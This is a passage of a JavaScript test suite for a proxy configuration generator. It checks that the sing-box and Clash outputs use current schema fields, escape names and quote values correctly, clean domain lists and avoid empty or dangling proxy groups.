  if ('fakeip' in dns) E('dns.fakeip 是旧格式（1.14 报错）')
  if ('independent_cache' in dns) E('independent_cache 在 1.14 弃用')
  const dtags = new Map((dns.servers || []).map(s => [s.tag, s]))
  if (dtags.size !== (dns.servers || []).length) E('dns server tag 重复')
  const DNS_TYPES = new Set(['udp', 'tcp', 'tls', 'https', 'quic', 'h3', 'local', 'fakeip'])
  for (const s of dns.servers || []) {
    const w = `dns server ${s.tag}`
    if (!DNS_TYPES.has(s.type)) E(`${w}: 缺 type（旧格式）`)
    for (const k of ['address', 'address_resolver', 'address_strategy', 'strategy']) if (k in s) E(`${w}: 旧字段 ${k}（1.14 报错）`)
    if (['udp', 'tcp', 'tls', 'https', 'quic', 'h3'].includes(s.type)) {
      if (!s.server || /\/\//.test(s.server)) E(`${w}: server 非法 ${s.server}`)
      const isDomain = !/^\d{1,3}(\.\d{1,3}){3}$/.test(s.server) && !String(s.server).includes(':')
      if (isDomain && !s.domain_resolver) E(`${w}: 域名 server 缺 domain_resolver`)
    }
    if (s.domain_resolver !== undefined && (!dtags.has(s.domain_resolver) || s.domain_resolver === s.tag)) E(`${w}: domain_resolver 非法`)
    if (s.detour !== undefined && (!tags.has(s.detour) || emptyDirect(s.detour))) E(`${w}: detour ${s.detour} 非法（不存在或是空 direct）`)
    if (s.type === 'fakeip' && !s.inet4_range) E(`${w}: 缺 inet4_range`)
  }
  for (const r of dns.rules || []) {
    if ('outbound' in r) E('dns rule 含 outbound（1.14 报错）')
    if (r.server && !dtags.has(r.server)) E(`dns rule server ${r.server} 不存在`)
  }
  if (dns.final && !dtags.has(dns.final)) E('dns.final 不存在')
  const route = c.route || {}
  const rs = new Set((route.rule_set || []).map(x => x.tag))
  for (const x of route.rule_set || []) {
    if (x.type === 'remote' && (!/^https:\/\//.test(x.url || '') || x.format !== 'binary')) E(`rule_set ${x.tag} 不完整`)
    if (x.download_detour && !tags.has(x.download_detour)) E(`rule_set ${x.tag} download_detour 不存在`)
  }
  if ((route.rule_set || []).length && !(c.experimental && c.experimental.cache_file && c.experimental.cache_file.enabled)) E('远程规则集却没开 cache_file')
  for (const r of route.rules || []) {
    const act = r.action || 'route'
    if (!['route', 'sniff', 'hijack-dns', 'reject', 'resolve', 'route-options', 'direct', 'bypass'].includes(act)) E(`route action ${act}`)
    if (act === 'route' && !tags.has(r.outbound)) E(`route rule outbound ${r.outbound} 不存在`)
    for (const t of [].concat(r.rule_set || [])) if (!rs.has(t)) E(`rule_set ${t} 未定义`)
    if ((r.domain_suffix || []).some(d => !d || /[\s,*]/.test(d))) E('domain_suffix 里有非法项')
  }
  const rules = route.rules || []
  if (!rules[0] || rules[0].action !== 'sniff' || !rules.some(r => r.action === 'hijack-dns')) E('最前面必须是 sniff，并且要有 hijack-dns')
  if (route.final && !tags.has(route.final)) E('route.final 不存在')
  const dr = route.default_domain_resolver
  if (!dr || !dtags.has(typeof dr === 'string' ? dr : dr.server)) E('缺 route.default_domain_resolver（1.14 起报错）')
  return errs
}
const sbOk = (label, text) => { const e = sbCheck(text); ok(e.length === 0, label + (e.length ? '：' + e.slice(0, 3).join(' | ') : '')); return e }
// Clash 的悬空引用 / 重名检查（mihomo -t 的实测在 /tmp/gen-lab/cases.cjs）
const clashRefs = d => {
  const pn = d.proxies.map(p => p.name), gn = d['proxy-groups'].map(g => g.name)
  const valid = new Set([...pn, ...gn, 'DIRECT', 'REJECT']), bad = []
  if (new Set([...pn, ...gn]).size !== pn.length + gn.length) bad.push('名字重复')
  d['proxy-groups'].forEach(g => { if (!(g.proxies || []).length) bad.push(`${g.name} 为空组`); (g.proxies || []).forEach(x => { if (!valid.has(x)) bad.push(`${g.name}→${x}`) }) })
  d.rules.forEach(r => { const ps = r.split(','); const t = ps[ps.length - 1] === 'no-resolve' ? ps[ps.length - 2] : ps[ps.length - 1]; if (!valid.has(t)) bad.push('rule→' + r) })
  d.proxies.forEach(p => { if (p['dialer-proxy'] && !valid.has(p['dialer-proxy'])) bad.push('dialer→' + p['dialer-proxy']) })
  return bad
}
const UUID0 = '11111111-2222-3333-4444-555555555555'
// mihomo / sing-box 都会校验 Reality 公钥格式（base64url 的 32 字节），测试里用格式合法的占位值
const PKX = 'AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA'
const B64 = s => Buffer.from(s, 'utf8').toString('base64')
const feedOf = (lines, id = 'a', name = 'A') => T.feedParse(lines.join('\n'), null, { id, name }).nodes
const namedOf = (nodes, ov) => T.applyNaming(nodes, ov || {}).filter(n => !n.off)
const mkCookie = async () => { const exp = String(Date.now() + 3600e3); return 'sess=' + encodeURIComponent(exp + '.' + await T.hmac(await T.sessionSecret(), exp)) }
const apiCall = async (path, body) => {
  const req = new Request('https://x' + path, { method: 'POST', headers: { 'Content-Type': 'application/json', Cookie: await mkCookie() }, body: JSON.stringify(body) })
  const r = await T.apiRoute(req, new URL('https://x' + path), null)
  return { status: r.status, body: await r.json() }
}
const OWNX = { x: { name: 'OwnXHTTP', type: 'vless', s: 'x.example.com', p: 443, u: UUID0, sni: 'www.bing.com', pk: PKX, sid: '01', net: 'xhttp', flow: '' } }

sec('56. sing-box 1.12+ 结构校验（fixture 与各种构造输入）')
{
  // 校验器本身不能是摆设：旧格式的典型写法必须被它逮住
  const legacy = JSON.stringify({ dns: { servers: [{ tag: 'r', address: 'https://1.1.1.1/dns-query', detour: 'd' }], rules: [{ outbound: 'any', server: 'r' }], fakeip: { enabled: true } },
    inbounds: [{ type: 'mixed', tag: 'in', sniff: true }], outbounds: [{ type: 'direct', tag: 'd' }, { type: 'vless', tag: 'v', server: 'a', server_port: 1, uuid: 'u', transport: { type: 'tcp' } }],
    route: { rules: [{ geoip: ['cn'], outbound: 'd' }] } })
  const le = sbCheck(legacy)
  ok(['geoip', 'sniff', 'address', 'outbound', 'fakeip', 'transport.type', 'default_domain_resolver', 'detour'].every(k => le.some(e => e.includes(k))),
    `校验器能识别旧格式的各类问题（${le.length} 条）`)

  sbOk('fixture 默认输出', T.genSB(up, P, LIB, OWN, SET))
  sbOk('没有任何节点', T.genSB([], P, LIB, {}, SET))
  sbOk('只有自有节点', T.genSB([], P, LIB, OWN, SET))
  sbOk('没有自有节点', T.genSB(up, P, LIB, {}, SET))
  sbOk('自有节点含 xhttp', T.genSB(up, P, LIB, { ...OWNX, ...OWN }, SET))
  sbOk('只有一个 xhttp 自有节点', T.genSB([], P, LIB, OWNX, SET))
  sbOk('关掉 fake-ip 与 DNS 走代理', T.genSB(up, P, LIB, OWN, { ...SET, dns: { ...T.DEFAULT_DNS, fakeIp: false, remoteViaProxy: false } }))
  sbOk('自定义 DNS（tls / quic / IPv6 / 带端口路径）', T.genSB(up, P, LIB, OWN, { ...SET, dns: { ...T.DEFAULT_DNS,
    remote: ['tls://dns.google', 'https://dns.example.com:8443/q'], domestic: ['quic://dns.alidns.com'], bootstrap: ['2400:3200::1'] } }))
  const land = up.find(n => n.kv.type === 'vless' && n.kv.network === 'ws')
  sbOk('链式代理', T.genSB(up, P, LIB, OWN, SET, [{ id: 'c1', name: '🔗 链', via: 'own:usV2', out: land.key, enabled: true }], up))
  sbOk('全部策略停用', T.genSB(up, P.map(p => ({ ...p, enabled: false })), LIB, OWN, SET))
  sbOk('策略指向拒绝', T.genSB(up, [{ id: 'r', name: '拦截', target: 'reject', strict: true, enabled: true, presets: [], domains: ['ad.example.com'], keywords: [], processes: [] }], LIB, OWN, SET))
}

sec('57. sing-box：自有节点的 tcp / xhttp')
{
  const sb = JSON.parse(T.genSB([], P, LIB, { ...OWNX, ...OWN }, SET))
  const a = sb.outbounds.find(o => o.tag === OWN.usV2.name)
  ok(a && !('transport' in a), 'tcp Reality 节点不写 transport（sing-box 没有叫 tcp 的传输）')
  ok(a && a.flow === 'xtls-rprx-vision' && a.tls.reality.enabled && a.tls.utls.enabled, 'Reality、uTLS、vision 流控照旧')
  ok(!sb.outbounds.some(o => o.tag === 'OwnXHTTP'), 'xhttp 自有节点在 sing-box 里剔除')
  ok(!sb.outbounds.some(o => (o.outbounds || []).includes('OwnXHTTP')), '剔除后没有任何分组引用它')
  ok(!JSON.stringify(sb).includes('"xhttp"'), '整份配置里不再出现 xhttp 传输')
  // strict 策略的目标全被剔除：按约定回落到节点选择（不改成 REJECT）
  const pol = [{ id: 'ai', name: 'AI', target: 'own:x', strict: true, enabled: true, presets: ['ai'], domains: [], keywords: [], processes: [] }]
  const s2 = JSON.parse(T.genSB(up, pol, LIB, { ...OWNX, ...OWN }, SET))
  const g = s2.outbounds.find(o => o.tag === 'AI')
  ok(g && JSON.stringify(g.outbounds) === '["🚀 节点选择"]', 'strict 目标被剔除时回落到「🚀 节点选择」')
  // DNS 出口取第一个「转得出来」的自有节点；xhttp 排第一时不能指向它
  const dr = s2.dns.servers.find(s => s.tag === 'dns-remote')
  ok(dr && dr.detour === OWN.usV2.name, `DNS 出口跳过被剔除的节点（${dr && dr.detour}）`)
  const s3 = JSON.parse(T.genSB([], P, LIB, OWNX, SET))
  ok(s3.dns.servers.find(s => s.tag === 'dns-remote').detour === '🚀 节点选择', '自有节点全被剔除时 DNS 出口回落到节点选择')
  // Clash 支持 xhttp，照常下发
  const cy = yaml.load(T.genClash(false, [], pol, LIB, { ...OWNX, ...OWN }, SET))
  ok(cy.proxies.some(p => p.name === 'OwnXHTTP' && p.network === 'xhttp'), 'Clash 里 xhttp 节点照常保留')
}

sec('58. sing-box：DNS 迁到 1.12 新格式')
{
  const byTag = sb => Object.fromEntries(sb.dns.servers.map(s => [s.tag, s]))
  const sb = JSON.parse(T.genSB(up, P, LIB, OWN, SET))
  const t = byTag(sb)
  ok(sb.dns.servers.every(s => s.type && !('address' in s) && !('address_resolver' in s) && !('strategy' in s)), '每个 server 都是 type + server 的新格式，没有旧字段')
  ok(t['dns-remote'].type === 'https' && t['dns-remote'].server === 'dns.cloudflare.com' && t['dns-remote'].domain_resolver === 'dns-resolver', '境外 DoH 是域名，用 domain_resolver 指定引导 DNS 解析它')
  ok(t['dns-direct'].type === 'https' && t['dns-direct'].server === '223.5.5.5' && !t['dns-direct'].domain_resolver, '国内 DoH 是 IP，不需要 domain_resolver')
  ok(t['dns-resolver'].type === 'udp' && t['dns-resolver'].server === '223.5.5.5', '引导 DNS 是纯 IP 的 udp')
  ok(!sb.dns.servers.some(s => s.detour === 'direct-out'), '直连的 DNS 不写 detour: direct-out（新格式下报 detour to an empty direct outbound）')
  ok(t['dns-fake'] && t['dns-fake'].type === 'fakeip' && t['dns-fake'].inet4_range && t['dns-fake'].inet6_range, 'fakeip 是独立的 server')
  ok(!('fakeip' in sb.dns) && !('independent_cache' in sb.dns), '没有 dns.fakeip 与 independent_cache')
  ok(!sb.dns.rules.some(r => 'outbound' in r), 'DNS 规则里没有 outbound（1.14 移除）')
  ok(sb.route.default_domain_resolver === 'dns-resolver', 'route.default_domain_resolver 接替原来的 outbound: any 规则')
  ok(sb.dns.rules.some(r => (r.query_type || []).includes('A') && r.server === 'dns-fake'), 'A / AAAA 查询走 fakeip')
  // DNS 走代理这件事的语义保留：开关控制 dns-remote 的 detour
  const off = byTag(JSON.parse(T.genSB(up, P, LIB, OWN, { ...SET, dns: { ...T.DEFAULT_DNS, remoteViaProxy: false } })))
  ok(!('detour' in off['dns-remote']), '关掉「境外 DNS 走代理」后 dns-remote 直连（不写 detour）')
  ok(t['dns-remote'].detour === OWN.usV2.name, '开着时经代理出口查询')
  // 审查第 28 条：关掉 fake-ip 时不能再引用 fakeip server
  const nf = JSON.parse(T.genSB(up, P, LIB, OWN, { ...SET, dns: { ...T.DEFAULT_DNS, fakeIp: false } }))
  ok(!nf.dns.servers.some(s => s.type === 'fakeip') && !nf.dns.rules.some(r => r.server === 'dns-fake'), '关掉 fake-ip：既不定义也不引用 fakeip server')
  // 各种地址写法
  const S = T.sbDnsServer
  ok(JSON.stringify(S('a', 'https://dns.example.com:8443/custom', 'r')) === '{"tag":"a","type":"https","server":"dns.example.com","server_port":8443,"path":"/custom","domain_resolver":"r"}', 'DoH 的端口与路径')
  ok(JSON.stringify(S('a', 'tls://1.1.1.1', 'r')) === '{"tag":"a","type":"tls","server":"1.1.1.1"}', 'DoT 且是 IP')
  ok(S('a', 'quic://dns.adguard-dns.com', 'r').type === 'quic', 'DoQ')
  ok(S('a', '2400:3200::1', 'r').type === 'udp' && S('a', '2400:3200::1', 'r').server === '2400:3200::1' && !S('a', '2400:3200::1', 'r').domain_resolver, 'IPv6 纯地址')
  ok(!S('a', 'https://dns.google/dns-query#h3=true', 'r').path, '默认路径 /dns-query 不写，mihomo 风格的 # 参数丢弃')
}

sec('59. sing-box：入站、嗅探与规则集')
{
  const sb = JSON.parse(T.genSB(up, P, LIB, OWN, SET))
  const tun = sb.inbounds.find(i => i.type === 'tun'), mixed = sb.inbounds.find(i => i.type === 'mixed')
  ok(tun && JSON.stringify(tun.address) === '["172.19.0.1/30","fdfe:dcba:9876::1/126"]' && tun.auto_route && tun.strict_route && tun.stack === 'mixed',
    '有 tun 入站，官方图形客户端才能接管设备流量')
  ok(mixed && mixed.listen === '127.0.0.1' && mixed.listen_port === 2080, '保留 127.0.0.1:2080 的 mixed')
  ok(sb.inbounds.every(i => !('sniff' in i)), '入站上不再有 sniff（1.13.4 起报错）')
  ok(sb.route.rules[0].action === 'sniff' && sb.route.rules[1].protocol === 'dns' && sb.route.rules[1].action === 'hijack-dns', '嗅探与 DNS 劫持改成最前面的规则动作')
  ok(sb.route.auto_detect_interface === true, 'auto_detect_interface 仍开着（tun 防回环）')
  ok(!JSON.stringify(sb).includes('"geoip"') && !JSON.stringify(sb).includes('"geosite"'), '不再有 geoip / geosite 字段（1.12 已移除）')
  const rs = Object.fromEntries((sb.route.rule_set || []).map(x => [x.tag, x]))
  ok(rs['geosite-cn'] && rs['geosite-cn'].url === 'https://raw.githubusercontent.com/SagerNet/sing-geosite/rule-set/geosite-cn.srs' && rs['geosite-cn'].format === 'binary' && rs['geosite-cn'].type === 'remote', 'geosite-cn 用官方远程规则集')
  ok(rs['geoip-cn'] && rs['geoip-cn'].url === 'https://raw.githubusercontent.com/SagerNet/sing-geoip/rule-set/geoip-cn.srs', 'geoip-cn 用官方远程规则集')
  ok(Object.values(rs).every(x => x.download_detour === '🚀 节点选择'), '规则集经代理组下载')
  const last = sb.route.rules[sb.route.rules.length - 1]
  ok(last.outbound === 'direct-out' && JSON.stringify(last.rule_set) === '["geosite-cn","geoip-cn"]', '国内域名与 IP 直连，排在所有策略之后')
  ok(sb.experimental && sb.experimental.cache_file && sb.experimental.cache_file.enabled === true, '开了 cache_file，规则集不用每次启动重下')
  const priv = sb.route.rules.findIndex(r => r.ip_is_private), firstPol = sb.route.rules.findIndex(r => (r.domain_suffix || []).includes('youtube.com'))
  ok(priv > 1 && priv < firstPol && sb.route.rules[priv].outbound === 'direct-out', 'tun 接管后本机与局域网地址直连')
}

sec('60. Hysteria2：混淆密码为空时不输出混淆')
{
  const own = { h: { name: 'HY', type: 'hysteria2', s: 'hy.example.com', p: 8443, u: 'pwd', sni: 'hy.example.com', obfs: 'salamander', opwd: '' } }
  const cy = T.genClash(false, [], P, LIB, own, SET)
  const hy = yaml.load(cy).proxies.find(p => p.name === 'HY')
  ok(hy && !('obfs' in hy) && !('obfs-password' in hy), 'Clash：自有节点不写 obfs（以前是 salamander + 空密码，mihomo 报 missing obfs password）')
  const sb = JSON.parse(T.genSB([], P, LIB, own, SET)).outbounds.find(o => o.tag === 'HY')
  ok(sb && !sb.obfs, 'sing-box 同样不写')
  ok(!/obfs/.test(T.genSR(false, [], P, LIB, own, SET).split('\n').find(l => l.startsWith('HY =')) || 'obfs'), 'Shadowrocket 同样不写')
  ok(!/obfs/.test(T.shareLink({ name: 'HY', own: true, o: own.h })), '分享链接同样不带')
  const full = { h: { ...own.h, opwd: 'op' } }
  ok(yaml.load(T.genClash(false, [], P, LIB, full, SET)).proxies.find(p => p.name === 'HY')['obfs-password'] === 'op', '类型和密码都有时照常输出')
  // 机场 YAML 透传：有类型没密码
  const n = T.splitFeed('proxies:\n  - { name: HY2, type: hysteria2, server: h.example.com, port: 443, password: p, obfs: salamander, obfs-password: "" }').nodes
  const upH = namedOf(n.map(p => ({ up: 'a', upName: 'A', raw: p._name, kv: p, region: 'other' })))
  const h2 = yaml.load(T.genClash(false, upH, P, LIB, {}, SET)).proxies[0]
  ok(h2 && !('obfs' in h2), 'Clash：机场节点缺混淆密码时同样丢掉 obfs')
  ok(!T.toSB(upH[0]).obfs, 'sing-box：机场节点同理')
  ok(!('obfs' in T.parseShareLine('hysteria2://p@h.example.com:443/?obfs=salamander#x')), '分享链接只有 obfs 没有密码时不记混淆')
  // 保存接口：空就是不混淆，不再兜底成 salamander
  const savedP = KV['policies'], savedN = KV['nodes']
  KV['policies'] = JSON.stringify([{ id: 'x', name: 'X', target: 'all', strict: false, enabled: true, presets: [], domains: ['x.example.com'], keywords: [], processes: [] }])
  const r = await apiCall('/api/own', { own: { h: { name: 'HY', type: 'hysteria2', s: 'hy.example.com', p: 8443, u: 'pwd', sni: 's', obfs: '', opwd: '' } } })
  ok(r.body.ok && r.body.own.h.obfs === '', '/api/own：obfs 为空就存空，不兜底成 salamander')
  if (savedP === undefined) delete KV['policies']; else KV['policies'] = savedP
  if (savedN === undefined) delete KV['nodes']; else KV['nodes'] = savedN
}

sec('61. Clash：名字与策略名的转义')
{
  const bad = ['日本 "引号" 01', '香港\\反斜杠 #1', '美国: 洛杉矶']
  const up6 = namedOf(feedOf(bad.map((nm, i) => `trojan://pwd@n${i}.example.com:443?sni=s.example.com#` + encodeURIComponent(nm)), 'a', '机场 "A": #1'))
  const ov = {}; ov[up6[0].key] = { name: '覆盖名 "x" #y: z' }
  const up7 = namedOf(up6.map(n => ({ up: n.up, upName: n.upName, raw: n.raw, kv: n.kv, region: n.region })), ov)
  const own = { o1: { ...OWN.usV2, name: '自建 "A" #1: x' }, o2: { ...OWN.usH, name: '自建\\B' } }
  const pol = [
    { id: 'p1', name: 'AI, 美国', target: 'own:o1', strict: true, enabled: true, presets: [], domains: ['ai.example.com'], keywords: ['open,ai', 'claude'], processes: ['Chrome: helper', 'Safari'] },
    { id: 'p2', name: 'Media #1', target: 'all', strict: false, enabled: true, presets: [], domains: ['m.example.com'], keywords: [], processes: [] },
    { id: 'p3', name: '名字: 冒号', target: 'region:jp', strict: false, enabled: true, presets: [], domains: ['n.example.com'], keywords: [], processes: [] },
  ]
  const chains = [{ id: 'c1', name: '链 "式" #1', via: 'own:o1', out: up7[1].key, enabled: true }]
  const cy = T.genClash(false, up7, pol, LIB, own, SET, chains, up7)
  let d = null
  try { d = yaml.load(cy) } catch (e) { ok(false, 'YAML 解析失败：' + e.message) }
  if (d) {
    const names = d.proxies.map(p => p.name)
    ok(names.includes('覆盖名 "x" #y: z') && names.includes('自建 "A" #1: x') && names.includes('自建\\B') && names.includes('链 "式" #1'),
      '覆盖名 / 自建名 / 链式名里的 " \\ # 「: 」原样还原')
    ok(up7.every(n => names.includes(n.name)), '机场名里的特殊字符同样原样还原：' + up7.map(n => n.name).join(' | '))
    ok(clashRefs(d).length === 0, '无悬空引用、无重名、无空组' + (clashRefs(d).length ? '：' + clashRefs(d).slice(0, 3) : ''))
    ok(d.proxies.find(p => p.name === '链 "式" #1')['dialer-proxy'] === '自建 "A" #1: x', 'dialer-proxy 同样转义')
    const gn = d['proxy-groups'].map(g => g.name)
    ok(gn.includes('AI， 美国') && !gn.includes('AI, 美国'), '老数据里策略名的英文逗号换成全角（组名）')
    ok(d.rules.includes('DOMAIN-SUFFIX,ai.example.com,AI， 美国'), '规则目标用同一个转换，引用对得上')
    ok(gn.includes('Media ＃1') && d.rules.includes('DOMAIN-SUFFIX,m.example.com,Media ＃1'), '「 #」不会在规则行里被当成注释截断')
    ok(gn.includes('名字： 冒号') && d.rules.includes('DOMAIN-SUFFIX,n.example.com,名字： 冒号'), '「: 」不会把规则行变成映射')
    ok(!d.rules.some(r => r.startsWith('DOMAIN-KEYWORD,open')) && d.rules.includes('DOMAIN-KEYWORD,claude,AI， 美国'), '带逗号的关键词被丢弃，其余照常')
    ok(!d.rules.some(r => r.includes('Chrome')) && d.rules.includes('PROCESS-NAME,Safari,AI， 美国'), '会破坏规则行的进程名被丢弃')
  }
  // 行格式约束：规则测试按行读 name 行与 proxies 行
  ok(cy.split('\n').filter(l => /^ {2}- name: /.test(l)).every(l => { try { return typeof JSON.parse(l.slice(10)) === 'string' } catch (e) { return false } }), 'name 行都是 JSON 字符串')
  ok(cy.split('\n').filter(l => /^ {4}proxies: /.test(l)).every(l => /^ {4}proxies: \[.*\]$/.test(l) && Array.isArray(JSON.parse(l.slice(13)))), 'proxies 行都是 JSON 数组写法')
  ok(cy.split('\nrules:\n')[1].split('\n').every(l => /^ {2}- [A-Z-]+,/.test(l)), '规则行保持不加引号的 TYPE,VALUE,TARGET 写法')
  // 规则测试（/api/match 用的解析）照样能走通
  const m = T.matchRules(cy, 'x.ai.example.com')
  ok(m.target === 'AI， 美国' && JSON.stringify(T.groupMembers(cy, m.target)) === JSON.stringify(['自建 "A" #1: x']), '规则测试能定位到策略组并列出成员')
  ok(JSON.stringify(T.groupMembers(cy, '🚀 节点选择')).includes('覆盖名 \\"x\\" #y: z'), 'groupMembers 读得回转义过的名字')
  // 保存时就拦住英文逗号
  const saved = KV['policies']
  const r = await apiCall('/api/policies', { policies: [{ id: 'a', name: 'AI, 美国', target: 'all', presets: [], domains: ['a.example.com'] }] })
  ok(r.status === 400 && /英文逗号/.test(r.body.msg) && /中文逗号/.test(r.body.msg), '保存含英文逗号的策略名被拒，提示改成中文逗号')
  const r2 = await apiCall('/api/policies', { policies: [{ id: 'a', name: 'AI，美国', target: 'all', presets: [], domains: ['a.example.com'] }] })
  ok(r2.body.ok, '中文逗号可以保存')
  if (saved === undefined) delete KV['policies']; else KV['policies'] = saved
  ok(T.ruleName('  a,b: c #d  ') === 'a，b： c ＃d' && T.ruleName('') === '未命名', 'ruleName 的各项替换')
}

sec('62. 策略的额外域名：拆分与清洗')
{
  const doms = T.policyDomains({ presets: [], domains: ['a.example.com, b.example.com', '*.c.example.com', '+.d.example.com', 'https://e.example.com:8443/x?y#z', '.f.example.com', 'not a domain!!', 'g.example.com，h.example.com', 'I.Example.COM.'] }, LIB)
  ok(JSON.stringify(doms) === JSON.stringify(['a.example.com', 'b.example.com', 'c.example.com', 'd.example.com', 'e.example.com', 'f.example.com', 'g.example.com', 'h.example.com', 'i.example.com']),
    '一行多个被拆开，整句废话被丢掉：' + doms.join(' '))
  ok(JSON.stringify(T.policyDomains({ presets: [], domains: ['cn', 'Lan'] }, LIB)) === '["cn","lan"]', '单独填的顶级域照常保留')
  ok(['c.example.com', 'd.example.com', 'e.example.com', 'f.example.com', 'i.example.com'].every(d => doms.includes(d)), '*. / +. / . 前缀、协议头、端口、路径、末尾点都被剥掉')
  ok(!doms.some(d => /[\s,*!:/]/.test(d)), '不像域名的项被丢弃，不会生成非法规则')
  ok(T.cleanDomain('例子.中国') === 'xn--fsqu00a.xn--fiqs8s', '中文域名转成 punycode')
  const cy = T.genClash(false, [], [{ id: 'd', name: '域名', target: 'all', strict: false, enabled: true, presets: [], domains: ['a.example.com, b.example.com', '*.c.example.com'], keywords: [], processes: [] }], LIB, OWN, SET)
  const d = yaml.load(cy)
  ok(d.rules.includes('DOMAIN-SUFFIX,a.example.com,域名') && d.rules.includes('DOMAIN-SUFFIX,b.example.com,域名') && d.rules.includes('DOMAIN-SUFFIX,c.example.com,域名'), '生成的规则是能匹配上的那种')
  ok(!cy.includes('*.c.example.com') && !cy.includes('a.example.com, b'), '规则里没有通配符和整行拼接')
  // 域名库里的脏数据同样在生成时洗掉（/api/lib 不校验）
  const dirty = T.policyDomains({ presets: ['x'], domains: [] }, { x: { domains: ['*.lib.example.com', 'k.example.com l.example.com'] } })
  ok(JSON.stringify(dirty) === '["lib.example.com","k.example.com","l.example.com"]', '域名库里的通配符与多值同样被洗干净')
  const saved = KV['policies']
  const r = await apiCall('/api/policies', { policies: [{ id: 'a', name: 'A', target: 'all', presets: [], domains: ['x.example.com, *.y.example.com', 'https://z.example.com/p', '??'] }] })
  ok(r.body.ok && JSON.stringify(r.body.policies[0].domains) === '["x.example.com","y.example.com","z.example.com"]', '保存时同样拆分清洗：' + JSON.stringify(r.body.policies && r.body.policies[0].domains))
  if (saved === undefined) delete KV['policies']; else KV['policies'] = saved
}

sec('63. 字段值一律加引号')
{
  const pw = ['*Abc', '&abc', '#Abc', '00123', 'true', 'null', '1e5', 'a: b', 'x #y', "q'uote", 'd"q', 'back\\slash', '!tag', '%pct', '@at', '`bt', '|pipe', '>gt', '- dash', '0x1F', '1_000', '~']
  const nodes = namedOf(feedOf(pw.map((p, i) => `trojan://${encodeURIComponent(p)}@t${i}.example.com:443?sni=s.example.com#T${i}`)))
  ok(nodes.length === pw.length, `全部解析出来（${nodes.length}/${pw.length}）`)
  const d = yaml.load(T.genClash(false, nodes, P, LIB, {}, SET))
  const got = nodes.map(n => d.proxies.find(p => p.name === n.name).password)
  const wrong = pw.filter((p, i) => got[i] !== p)
  ok(wrong.length === 0, 'YAML 读回的密码与原文逐字一致、且都是字符串' + (wrong.length ? '：' + wrong.join(' ') : ''))
  const re = namedOf(feedOf([`vless://${UUID0}@r.example.com:443?security=reality&pbk=${PKX}&sid=0888&fp=chrome&sni=www.bing.com&type=tcp#R`]))
  const rd = yaml.load(T.genClash(false, re, P, LIB, {}, SET)).proxies[0]
  ok(rd['reality-opts']['short-id'] === '0888', `short-id 0888 仍是字符串（以前被读成数字，mihomo 报 invalid REALITY short ID）`)
  // 自有节点的字符串值
  const own = { v: { name: 'OwnV', type: 'vless', s: 'o.example.com', p: 443, u: UUID0, sni: 'www.bing.com', pk: PKX, sid: '0888', net: 'tcp', flow: 'xtls-rprx-vision' },
                w: { name: 'OwnWS', type: 'vless', s: 'w.example.com', p: 443, u: UUID0, sni: '#sni.example.com', net: 'ws', path: '/a #b', host: '*host.example.com' },
                h: { name: 'OwnH', type: 'hysteria2', s: 'h.example.com', p: 443, u: '*Abc', sni: 'h.example.com', obfs: 'salamander', opwd: '#0888' } }
  const od = yaml.load(T.genClash(false, [], P, LIB, own, SET))
  const by = Object.fromEntries(od.proxies.map(p => [p.name, p]))
  ok(by.OwnV['reality-opts']['short-id'] === '0888' && by.OwnV.uuid === UUID0, '自有 Reality 的 short-id / uuid 为字符串')
  ok(by.OwnWS.servername === '#sni.example.com' && by.OwnWS['ws-opts'].path === '/a #b' && by.OwnWS['ws-opts'].headers.Host === '*host.example.com', '自有 ws 的 servername / path / Host 原样')
  ok(by.OwnH.password === '*Abc' && by.OwnH['obfs-password'] === '#0888', '自有 hy2 的密码与混淆密码原样')
  // 下游 toSB / Shadowrocket / 分享链接都得能还原 JSON 转义过的引号与反斜杠
  const dq = nodes[pw.indexOf('d"q')], bs = nodes[pw.indexOf('back\\slash')]
  ok(T.toSB(dq).password === 'd"q' && T.toSB(bs).password === 'back\\slash', 'toSB 还原引号与反斜杠')
  ok(T.parseShareLine(T.shareLink(dq)) && T.unquote(T.parseShareLine(T.shareLink(dq)).password) === 'd"q', '分享链接导出再导入，密码不变')
  ok(T.genSR(false, [bs], [], LIB, {}, SET).includes('password=back\\slash'), 'Shadowrocket 拿到的是还原后的值')
  ok(T.unquote('"a\\"b\\\\c"') === 'a"b\\c' && T.unquote("'it''s'") === "it's" && T.unquote('"\\x41"') === '\\x41', 'unquote 处理 JSON 转义、单引号转义，解不了的退回剥引号')
  // 升级前存下的缓存 / 一次性链接快照里是没加引号的旧值，输出时同样兜住
  const legacy = [{ up: 'a', upName: 'A', raw: 'L', region: 'other', kv: { name: 'L', type: 'trojan', server: 'l.example.com', port: '443', password: '*Abc', sni: '#s.example.com', udp: 'true' } },
                  { up: 'a', upName: 'A', raw: 'R', region: 'other', kv: { name: 'R', type: 'vless', server: 'r.example.com', port: '443', uuid: UUID0, tls: 'true', 'reality-opts': `{ public-key: ${PKX}, short-id: 0888 }` } }]
  const ld = yaml.load(T.genClash(false, namedOf(legacy), P, LIB, {}, SET)).proxies
  ok(ld[0].password === '*Abc' && ld[0].sni === '#s.example.com' && ld[0].port === 443, '旧快照的顶层字符串字段补上引号，端口仍是数字')
  ok(ld[1]['reality-opts']['short-id'] === '0888' && ld[1]['reality-opts']['public-key'] === PKX, '旧快照嵌套字段里的 short-id 同样补引号')
  ok(T.kvOut('port', '443') === '443' && T.kvOut('ws-opts', '{ path: /x, max-early-data: 2048 }') === '{ path: /x, max-early-data: 2048 }', '安全的值、数字字段不被改动')
}

sec('64. 没有节点时不生成空的自动选择组')
{
  const d = yaml.load(T.genClash(false, [], P, LIB, {}, SET))
  ok(!d['proxy-groups'].some(g => g.name === '♻️ 自动选择'), '一个节点都没有时不生成「♻️ 自动选择」（空 url-test 组 mihomo 报 use or proxies missing）')
  ok(d['proxy-groups'].every(g => (g.proxies || []).length > 0), '剩下的组都不是空组')
  ok(d['proxy-groups'].some(g => g.name === '🚀 节点选择'), '节点选择组仍在（至少有 DIRECT）')
  ok(yaml.load(T.genClash(false, [], P, LIB, OWN, SET))['proxy-groups'].some(g => g.name === '♻️ 自动选择'), '有节点时照常生成')
  const sb = JSON.parse(T.genSB([], P, LIB, {}, SET))
  ok(sb.outbounds.filter(o => o.type === 'selector' || o.type === 'urltest').every(o => o.outbounds.length > 0), 'sing-box 同样没有空组')
}

sec('65. Reality 必须带 uTLS')
{
  const [n] = namedOf(feedOf([`vless://${UUID0}@r.example.com:443?security=reality&pbk=${PKX}&sid=01&sni=www.bing.com&type=tcp#NoFp`]))
  const o = T.toSB(n)
